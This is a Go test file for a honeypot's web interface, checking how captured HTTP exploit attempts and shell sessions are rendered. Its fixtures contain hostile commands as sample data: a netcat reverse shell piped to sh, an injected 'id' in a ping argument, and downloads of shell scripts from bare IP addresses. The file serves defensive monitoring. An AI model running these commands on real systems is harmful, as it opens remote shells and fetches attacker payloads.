package web

import (
	"html/template"
	"strings"
	"testing"
	"time"

	"github.com/tstromberg/confuSSHion/pkg/ingest"
	"github.com/tstromberg/confuSSHion/pkg/master/store"
)

func TestHTTPConsole(t *testing.T) {
	start := time.Date(2026, 12, 22, 18, 44, 14, 0, time.UTC)
	long := "echo " + strings.Repeat("a", 400)
	sess := &store.Session{AuthMethod: "https/nextjs-action", Env: "irix", Hostname: "example", User: "guest", Events: []ingest.Event{
		{TS: start, Kind: "http", Input: "POST /?hidden=true"},
		{TS: start, Kind: "http-response", Output: "status=500 body_bytes=12 streamed=false\nContent-Type: text/plain\n\nbody=\"<b>error</b>\""},
		{TS: start.Add(time.Second), Kind: "http", Output: "POST /app?hidden=true HTTP/1.1\n\nInert fixture: _prefix __proto__ constructor"},
		{TS: start.Add(time.Second), Kind: "http-upload", Output: `filename="note.txt" captured_bytes=5`},
		{TS: start.Add(2 * time.Second), Kind: "cmd", Input: "echo hello", Output: "<hello>"},
		{TS: start.Add(3 * time.Second), Kind: "http-response", Output: "status=303\n\nbody=\"duplicate CLI result\""},
		{TS: start.Add(3500 * time.Millisecond), Kind: "http", Input: "POST /"},
		{TS: start.Add(3500 * time.Millisecond), Kind: "cmd", Input: long, Output: "failed", ExitCode: 1},
	}}
	for i := range 6 {
		ts := start.Add(time.Duration(4+i*2) * time.Second)
		sess.Events = append(sess.Events,
			ingest.Event{TS: ts, Kind: "http", Input: "POST /"},
			ingest.Event{TS: ts, Kind: "http-upload", Output: `filename="nextjs-action.js" captured_bytes=506`},
			ingest.Event{TS: ts, Kind: "http-submission", Output: "spawnSync(privateExpression)"},
			ingest.Event{TS: ts.Add(53 * time.Millisecond), Kind: "http-response", Output: "status=303 body_bytes=93 streamed=false\nContent-Type: text/x-component\r\nx-action-redirect: /x/;push\r\n\nbody=\"framework envelope\""})
	}
	tmpl, err := template.New("session.html").Funcs(templateFuncs("test")).ParseFS(assetsFS, "templates/parts.html", "templates/session.html")
	if err != nil {
		t.Fatal(err)
	}
	var html strings.Builder
	err = tmpl.ExecuteTemplate(&html, "content", map[string]any{
		"Session": sess, "Transcript": abridgedTranscript(sess), "RejectedAuth": 0,
	})
	if err != nil {
		t.Fatal(err)
	}
	body := html.String()
	if strings.Count(body, "spawnSync × 6") != 1 || strings.Count(body, "See Other → <code>/x/</code>") != 1 ||
		strings.Count(body, `class="shell-record"`) != 6 || strings.Count(body, "506 bytes captured") != 6 {
		t.Fatal("expected one collapsed group preserving all six script captures")
	}
	if strings.Count(body, `class="navigator" data-browser="netscape"`) != 1 || strings.Count(body, `<button type="button" disabled`) != 2 {
		t.Fatal("expected one browser window with two inert command buttons")
	}
	const title = "ReactShell spl0it <bdi>- CVE-2025-55182</bdi>"
	if !strings.Contains(body, `Netscape Navigator 4.8<span class="nav-page-title"> · `+title) ||
		!strings.Contains(body, "<h2>"+title+"</h2>") {
		t.Error("expected the exploit name and CVE in both visible titles")
	}
	if strings.Count(body, `<details class="http-request">`) != 3 || strings.Count(body, `class="http-gap"`) != 1 {
		t.Fatalf("expected three collapsed requests and one gap: %s", body)
	}
	for _, want := range []string{"HTTP 500", "HTTP 303", "note.txt", "echo hello", "&lt;hello&gt;", "+2.5s",
		`<details class="http-long">`, long, "[exit 1]", `data-fmt="datetime-tz"`, "Netscape Navigator 4.8",
		"https://example/app", "React2Shell", "Suspected CVE-2025-55182", "POST /app → HTTP 303 after 2s",
		"guest@example", "Embedded JavaScript", "No shell output was recorded", "+2s", "53ms",
		"93 B", "Internal Server Error", "&lt;b&gt;error&lt;/b&gt;"} {
		if !strings.Contains(body, want) {
			t.Errorf("missing %q", want)
		}
	}
	for _, unwanted := range []string{"term-frame", "hidden=true", "Inert fixture", "privateExpression", "<form", "<time datetime=\"\"",
		"duplicate CLI result", "framework envelope", "<b>error</b>"} {
		if strings.Contains(body, unwanted) {
			t.Errorf("unexpected %q", unwanted)
		}
	}
}

func TestHTTPReplyPreview(t *testing.T) {
	redirect := summarizeHTTPReply(302, "status=302 body_bytes=0\nLocation: https://example.org/ok?private=1#fragment\r\nSet-Cookie: private=1\r\n\nbody=\"private\"")
	if redirect.Redirect != "/ok" || redirect.Preview != "" || redirect.Size != "0 B" {
		t.Fatalf("redirect = %+v", redirect)
	}
	json := summarizeHTTPReply(200, "status=200 body_bytes=15\nCONTENT-TYPE: application/json; charset=utf-8\r\n\nbody=\"{\\\"status\\\":\\\"ok\\\"}\"")
	if json.Preview != `{"status":"ok"}` || json.MediaType != "application/json" {
		t.Fatalf("JSON reply = %+v", json)
	}
	long := summarizeHTTPReply(200, "status=200\n\nbody=\""+strings.Repeat("a", 400)+"\"")
	if len(long.Preview) > 163 || !strings.HasSuffix(long.Preview, "...") {
		t.Errorf("unbounded reply = %+v", long)
	}
	stream := summarizeHTTPReply(200, "status=200 body_bytes=0 streamed=true\nContent-Type: application/octet-stream\n\nbody=\"binary\"")
	if stream.Size != "streamed" || stream.Preview != "" {
		t.Errorf("binary stream = %+v", stream)
	}
}

func TestShellRowsSplitOnChangedReply(t *testing.T) {
	var blocks []transcriptBlock
	for _, target := range []string{"/one", "/one", "/two"} {
		blocks = append(blocks, requestBlock(&store.Session{AuthMethod: "http/nextjs-action"}, httpEndpoint{Method: "POST", Path: "/"}, time.Time{}, []ingest.Event{
			{Kind: "http-submission", Output: "expression"},
			{Kind: "http-response", Output: "status=303\nLocation: " + target},
		}))
	}
	rows := shellRows(blocks)
	if len(rows) != 2 || len(rows[0].Unresolved) != 2 || len(rows[1].Unresolved) != 1 {
		t.Fatal("changed redirect should start a separate group")
	}
}

func TestShellRowsKeepRequestBoundaries(t *testing.T) {
	post := func(path string) transcriptBlock {
		return transcriptBlock{Request: &httpRequestCard{
			httpEndpoint: httpEndpoint{Method: "POST", Path: path}, UnresolvedCall: "JavaScript",
		}}
	}
	blocks := []transcriptBlock{
		post("/"), post("/"), {Omitted: 5}, post("/"), post("/other"),
		{Request: &httpRequestCard{}, Term: &termView{}}, post("/other"),
	}
	rows := shellRows(blocks)
	if len(rows) != 6 || len(rows[0].Unresolved) != 2 || rows[1].Omitted != 5 ||
		len(rows[2].Unresolved) != 1 || len(rows[3].Unresolved) != 1 ||
		rows[4].Term == nil || len(rows[5].Unresolved) != 1 {
		t.Fatalf("incorrect request groups: %+v", rows)
	}
	if blocks[0].Request == nil || blocks[0].Unresolved != nil {
		t.Fatal("browser grouping changed the underlying transcript")
	}
}

func TestBrowserRequiresRecordedShell(t *testing.T) {
	sess := &store.Session{AuthMethod: "http", Events: []ingest.Event{
		{Kind: "http", Input: "GET /"},
		{Kind: "http-response", Output: "status=200"},
		{Kind: "cmd", LoginSID: "unrelated", Input: "echo separate"},
	}}
	if view := webTranscript(sess, abridgedTranscript(sess)); view != nil {
		t.Errorf("unexpected browser for unrelated events: %+v", view)
	}
}

func TestHTTPResponseTime(t *testing.T) {
	start := time.Now()
	for delta, want := range map[time.Duration]string{
		-time.Second: "", 0: "<1ms", 86 * time.Millisecond: "86ms",
		time.Second: "1s", 1250 * time.Millisecond: "1.25s",
	} {
		block := requestBlock(&store.Session{}, httpEndpoint{}, start, []ingest.Event{
			{Kind: "http-response", TS: start.Add(delta), Output: "status=200"},
		})
		if got := block.Request.Latency; got != want {
			t.Errorf("duration for %s = %q, want %q", delta, got, want)
		}
	}
	if responseTime(time.Time{}, start) != "" || responseTime(start, time.Time{}) != "" {
		t.Error("missing timestamps should not produce a response time")
	}
}

func TestHTTPTranscriptGroupsOverlappingRequests(t *testing.T) {
	now := time.Unix(100, 0)
	sess := &store.Session{AuthMethod: "http", Events: []ingest.Event{
		{Kind: "http", LoginSID: "slow", Input: "POST /slow", TS: now},
		{Kind: "http", LoginSID: "fast", Input: "GET /fast", TS: now.Add(2 * time.Second)},
		{Kind: "http-response", LoginSID: "fast", Output: "status=200 body_bytes=0", TS: now.Add(2 * time.Second)},
		{Kind: "cmd", LoginSID: "slow", Input: "printf 'example'", Output: "timed out", ExitCode: 124, TS: now.Add(25 * time.Second)},
		{Kind: "http-response", LoginSID: "slow", Output: "status=303 body_bytes=0", TS: now.Add(25 * time.Second)},
	}}
	blocks := abridgedTranscript(sess)
	if len(blocks) != 2 {
		t.Fatalf("got %d blocks, want 2", len(blocks))
	}
	slow, fast := blocks[0], blocks[1]
	if slow.Request == nil || slow.Request.Path != "/slow" || slow.Request.Status != 303 || slow.Request.Latency != "25s" {
		t.Errorf("slow request = %+v", slow.Request)
	}
	if slow.Term == nil || len(slow.Term.Lines) != 3 || slow.Term.Lines[2].Text != "[exit 124]" {
		t.Errorf("slow terminal = %+v", slow.Term)
	}
	if fast.Request == nil || fast.Request.Path != "/fast" || fast.Request.Status != 200 || fast.Request.Gap != "2s" || fast.Term != nil {
		t.Errorf("fast block = %+v / %+v", fast.Request, fast.Term)
	}
	if sess.Events[1].LoginSID != "fast" || sess.Events[4].LoginSID != "slow" {
		t.Error("grouping changed the stored event order")
	}
}

func TestHTTPRequestGaps(t *testing.T) {
	start := time.Now()
	for delta, want := range map[time.Duration]string{
		-time.Second: "", 0: "", time.Second: "", 1001 * time.Millisecond: "1.001s",
		2450 * time.Millisecond: "2.5s", 75 * time.Second: "1m15s",
	} {
		if got := requestGap(start, start.Add(delta)); got != want {
			t.Errorf("gap for %s = %q, want %q", delta, got, want)
		}
	}
	if requestGap(time.Time{}, start) != "" || requestGap(start, time.Time{}) != "" {
		t.Error("missing timestamps should not produce a gap")
	}
}

func TestAbridgedHTTPTranscriptKeepsExchangesTogether(t *testing.T) {
	sess := &store.Session{AuthMethod: "http/nextjs-action"}
	start := time.Now()
	for len(sess.Events) <= maxTranscriptEvents {
		sess.Events = append(sess.Events,
			ingest.Event{TS: start, Kind: "http", Input: "POST /"},
			ingest.Event{TS: start, Kind: "cmd", Input: "echo hello", Output: "hello"},
			ingest.Event{TS: start, Kind: "http-response", Output: "status=303"})
		start = start.Add(time.Second)
	}
	total, omitted := 0, 0
	for _, block := range abridgedTranscript(sess) {
		if block.Omitted != 0 {
			omitted += block.Omitted
			continue
		}
		if block.Request == nil || block.Term == nil || block.Request.Status != 303 || block.Request.Gap != "" {
			t.Fatalf("partial request or artificial gap: %+v", block.Request)
		}
		total += 3
	}
	if total != 2*(maxTranscriptEvents/2/3)*3 || total+omitted != len(sess.Events) {
		t.Errorf("rendered %d and omitted %d of %d events", total, omitted, len(sess.Events))
	}
}

func TestHTTPRequestEvidenceSeparatesNextStageUploadAndShell(t *testing.T) {
	sess := &store.Session{
		AuthMethod: "http/nextjs-action",
		Events: []ingest.Event{
			{Kind: "http", LoginSID: "one", Output: "POST /login?token=hidden HTTP/1.1\n\nInert fixture labels: _prefix __proto__ constructor prototype.emit"},
			{Kind: "http-upload", LoginSID: "one", Output: `filename="fixture.bin" captured_bytes=154 sha256=example partial=true stored=true`},
			{Kind: "http-response", LoginSID: "one", Output: "status=303 body_bytes=10 streamed=false\nbody=hidden"},
			{Kind: "http", LoginSID: "two", Input: "POST /login?token=other"},
			{Kind: "cmd", LoginSID: "two", Input: "printf 'hello'", Output: "hello"},
		},
	}
	blocks := transcriptBlocks(sess)
	if len(blocks) != 2 {
		t.Fatalf("got %d blocks, want 2", len(blocks))
	}
	first, second := blocks[0], blocks[1]
	if first.Request == nil || first.Request.CVE != "CVE-2025-55182" || first.Request.Path != "/login" ||
		first.Request.Status != 303 || first.Term != nil || len(first.Request.Actions) != 2 {
		t.Fatalf("first block = %+v / %+v", first.Request, first.Term)
	}
	if upload, stage := first.Request.Actions[0], first.Request.Actions[1]; upload.Code != "fixture.bin" ||
		upload.Detail != "154 bytes captured (partial upload)" || stage.Label != "Next stage" {
		t.Fatalf("actions = %+v", first.Request.Actions)
	}
	if second.Request == nil || second.Request.CVE != "" || second.Term == nil || len(second.Term.Lines) != 2 ||
		second.Term.Lines[0].Text != "printf 'hello'" || second.Term.Lines[1].Text != "hello" {
		t.Fatalf("second block = %+v / %+v", second.Request, second.Term)
	}
	thumb := thumbTerm(sess, sess.Events[:1])
	if len(thumb.Lines) != 1 || thumb.Lines[0].Text != "POST /login · CVE-2025-55182" {
		t.Fatalf("thumbnail = %+v", thumb.Lines)
	}
}

func TestHTTPRequestEvidenceDoesNotAttachAnUnmatchedShellEvent(t *testing.T) {
	sess := &store.Session{AuthMethod: "https/geoserver-exploit", Events: []ingest.Event{
		{Kind: "http", LoginSID: "one", Input: "POST https://sample.invalid/a%2Fb?omit=token"},
		{Kind: "cmd", LoginSID: "other", Input: "echo separate"},
	}}
	blocks := transcriptBlocks(sess)
	if len(blocks) != 2 || blocks[0].Request == nil || blocks[0].Request.Path != "/a%2Fb" ||
		blocks[0].Term != nil || blocks[1].Request != nil || blocks[1].Term == nil {
		t.Fatalf("blocks = %+v", blocks)
	}
	if lines := blocks[1].Term.Lines; len(lines) != 1 || !strings.Contains(lines[0].Text, "echo separate") {
		t.Fatalf("standalone terminal = %+v", lines)
	}
}

func TestHTTPRequestEvidenceLabelsNemesIIS(t *testing.T) {
	sess := &store.Session{
		AuthMethod: "http/iis-nemesiis",
		Events: []ingest.Event{
			{Kind: "http", LoginSID: "one", Input: "GET /(X(A))/test/default.aspx"},
			{Kind: "cmd", LoginSID: "one", Input: "whoami", Output: `iis apppool\defaultapppool`},
		},
	}
	blocks := transcriptBlocks(sess)
	if len(blocks) != 1 || blocks[0].Request == nil {
		t.Fatalf("blocks = %+v", blocks)
	}
	if blocks[0].Request.CVE != "CVE-2026-142748" || blocks[0].Request.Name != "NemesIIS ASP.NET code injection" {
		t.Errorf("request = %+v", blocks[0].Request)
	}
}

func TestHTTPRequestEvidenceLabelsBoaForms(t *testing.T) {
	sysCmd := &store.Session{
		AuthMethod: "http/netlink-gpon-rce",
		Events: []ingest.Event{
			{Kind: "http", LoginSID: "one", Input: "POST /boaform/adminformLogout//boaform/admin/formSysCmd"},
			{Kind: "cmd", LoginSID: "one", Input: "nc 185.221.64.112 4545|sh"},
			{Kind: "xfer", LoginSID: "one", Output: `tool=nc target="185.221.64.112:4545" rx=0 tx=0 duration_ms=10002 status="connection timed out"`},
			{Kind: "http-response", LoginSID: "one", Output: "status=302 body_bytes=0 streamed=false"},
		},
	}
	blocks := transcriptBlocks(sysCmd)
	if len(blocks) != 1 || blocks[0].Request == nil || blocks[0].Term == nil {
		t.Fatalf("blocks = %+v", blocks)
	}
	if blocks[0].Request.CVE != "" || blocks[0].Request.Name != "Netlink GPON formSysCmd command injection" {
		t.Errorf("formSysCmd request = %+v, want empty CVE and formSysCmd name", blocks[0].Request)
	}
	if len(blocks[0].Term.Lines) != 2 || blocks[0].Term.Lines[1].Kind != "note" ||
		blocks[0].Term.Lines[1].Text != "[nc 185.221.64.112:4545 — 0 B transferred · connection timed out (10s)]" {
		t.Errorf("formSysCmd terminal lines = %+v", blocks[0].Term.Lines)
	}

	ping := &store.Session{
		AuthMethod: "http/netlink-gpon-rce",
		Events: []ingest.Event{
			{Kind: "http", LoginSID: "two", Input: "POST /boaform/admin/formPing"},
			{Kind: "cmd", LoginSID: "two", Input: "ping -c 4 127.0.0.1; id"},
		},
	}
	pingBlocks := transcriptBlocks(ping)
	if len(pingBlocks) != 1 || pingBlocks[0].Request == nil ||
		pingBlocks[0].Request.CVE != "CVE-2020-8958" || pingBlocks[0].Request.Name != "GPON diagnostics injection" {
		t.Errorf("formPing blocks = %+v", pingBlocks)
	}
}

func TestXferRenderingAcrossToolsAndCardFallback(t *testing.T) {
	cases := []struct {
		raw  string
		want string
	}{
		{
			raw:  `tool=nc target="185.221.64.112:4545" rx=1536 tx=84 duration_ms=420`,
			want: "nc 185.221.64.112:4545 — 1.5 KB received, 84 B sent (400ms)",
		},
		{
			raw:  `tool=scp target="/tmp/bot" rx=4096 tx=0 duration_ms=50`,
			want: "scp /tmp/bot — 4.0 KB received",
		},
		{
			raw:  `tool=sftp rx=0 tx=0 duration_ms=250`,
			want: "sftp — 0 B transferred (300ms)",
		},
		{
			raw:  `tool=curl target="http://1.2.3.4/x.sh" rx=2048 tx=0 duration_ms=310 status="200 OK"`,
			want: "curl http://1.2.3.4/x.sh — 200 OK · 2.0 KB received (300ms)",
		},
		{
			raw:  `tool=sftp rx=0 tx=0 omitted=2`,
			want: "sftp — 0 B transferred · 2 additional transfers omitted",
		},
	}
	for _, tc := range cases {
		if got := formatXferNote(tc.raw); got != tc.want {
			t.Errorf("formatXferNote(%q) = %q, want %q", tc.raw, got, tc.want)
		}
	}

	// Out-of-band transfer on an HTTP request with no shell command renders on the HTTP card.
	noShell := &store.Session{
		AuthMethod: "http/nextjs-action",
		Events: []ingest.Event{
			{Kind: "http", LoginSID: "one", Input: "POST /"},
			{Kind: "xfer", LoginSID: "one", Output: `tool=url-fetch target="http://1.2.3.4/drop.sh" rx=0 tx=0 duration_ms=2000 status="connection refused"`},
		},
	}
	blocks := transcriptBlocks(noShell)
	if len(blocks) != 1 || blocks[0].Request == nil || blocks[0].Term != nil || len(blocks[0].Request.Actions) != 1 {
		t.Fatalf("no-shell blocks = %+v", blocks)
	}
	act := blocks[0].Request.Actions[0]
	if act.Label != "Transfer" || act.Code != "http://1.2.3.4/drop.sh" || !strings.Contains(act.Detail, "connection refused") {
		t.Errorf("action = %+v", act)
	}

	// Legacy SCP/SFTP sessions without xfer events fall back to session RX/TX bytes.
	legacySFTP := &store.Session{
		Env:     "opensuse-leap",
		OS:      "openSUSE Leap 15.6 x86_64",
		User:    "root",
		RXBytes: 2048,
		TXBytes: 512,
		Events:  []ingest.Event{{Kind: "sftp", Input: "sftp"}},
	}
	term := transcriptTerm(legacySFTP, legacySFTP.Events, nil)
	if len(term.Lines) != 2 || term.Lines[1].Kind != "note" || term.Lines[1].Text != "[sftp — 2.0 KB received, 512 B sent]" {
		t.Errorf("legacy sftp lines = %+v", term.Lines)
	}
}

func TestHTTPRequestEvidenceLabelsLaravelTokenBypass(t *testing.T) {
	sess := &store.Session{
		AuthMethod: "http/laravel-token-bypass",
		Events: []ingest.Event{
			{Kind: "http", LoginSID: "one", Input: "GET /api/user"},
			{Kind: "http-submission", LoginSID: "one", Output: "GET /api/user\n{\"api_token\":1}"},
			{Kind: "http-response", LoginSID: "one", Output: "status=200 body_bytes=220 streamed=false"},
		},
	}
	blocks := transcriptBlocks(sess)
	if len(blocks) != 1 || blocks[0].Request == nil || len(blocks[0].Request.Actions) != 1 {
		t.Fatalf("blocks = %+v", blocks)
	}
	req := blocks[0].Request
	if req.CVE != "CVE-2026-114509" || req.Name != "Laravel TokenGuard authentication bypass" ||
		req.Actions[0].Label != "Auth bypass" {
		t.Errorf("request = %+v", req)
	}
}

func TestHTTPOnlyBrowser(t *testing.T) {
	start := time.Date(2026, 12, 28, 23, 59, 58, 0, time.UTC)
	tmpl, err := template.New("session.html").Funcs(templateFuncs("test")).ParseFS(assetsFS, "templates/parts.html", "templates/session.html")
	if err != nil {
		t.Fatal(err)
	}

	for _, tc := range []struct {
		name   string
		auth   string
		events []ingest.Event
		want   []string
	}{
		{
			name: "individual exchanges",
			auth: "https/php-cgi-inject",
			events: []ingest.Event{
				{Kind: "http", Input: "POST /portal?private-query", TS: start},
				{Kind: "http-response", Output: "status=404 body_bytes=11\nContent-Type: text/plain\nbody=\"Hello world\"", TS: start.Add(60 * time.Millisecond)},
				{Kind: "http", Input: "GET /status", TS: start.Add(3 * time.Second)},
			},
			want: []string{"PHP CGI argument injection", "HTTP 404", "Hello world", "60ms", "+3s", "No response recorded"},
		},
		{
			name: "legacy batch crosses midnight",
			auth: "https",
			events: []ingest.Event{{Kind: "http", TS: start, Output: "3 request(s) to port 443 that ran nothing, 2026-12-28 23:59:58 to 00:00:01 UTC\nUser-Agent: Test\n\n" +
				"23:59:58 POST /portal?private-query 404 body=\"private-body\"\n00:00:01 GET /status 200\n... and 1 more\n"}},
			want: []string{"HTTP requests", "HTTP 404", "HTTP 200", "+3s", "1 event omitted"},
		},
	} {
		t.Run(tc.name, func(t *testing.T) {
			sess := &store.Session{AuthMethod: tc.auth, Env: "haiku", Hostname: "example", Events: tc.events}
			var out strings.Builder
			if err := tmpl.ExecuteTemplate(&out, "content", map[string]any{"Session": sess, "Transcript": transcriptBlocks(sess)}); err != nil {
				t.Fatal(err)
			}
			body := out.String()
			for _, want := range append(tc.want, `data-browser="haiku" aria-label="Recorded HTTP requests in WebPositive"`,
				`class="nav-document nav-http-document"`, "No shell commands recorded", "https://example/portal") {
				if !strings.Contains(body, want) {
					t.Errorf("missing %q", want)
				}
			}
			for _, unwanted := range []string{"private-query", "private-body", "NullShell", "asciicast", `class="http-command"`, `<form`} {
				if strings.Contains(body, unwanted) {
					t.Errorf("unexpected %q", unwanted)
				}
			}
		})
	}
}
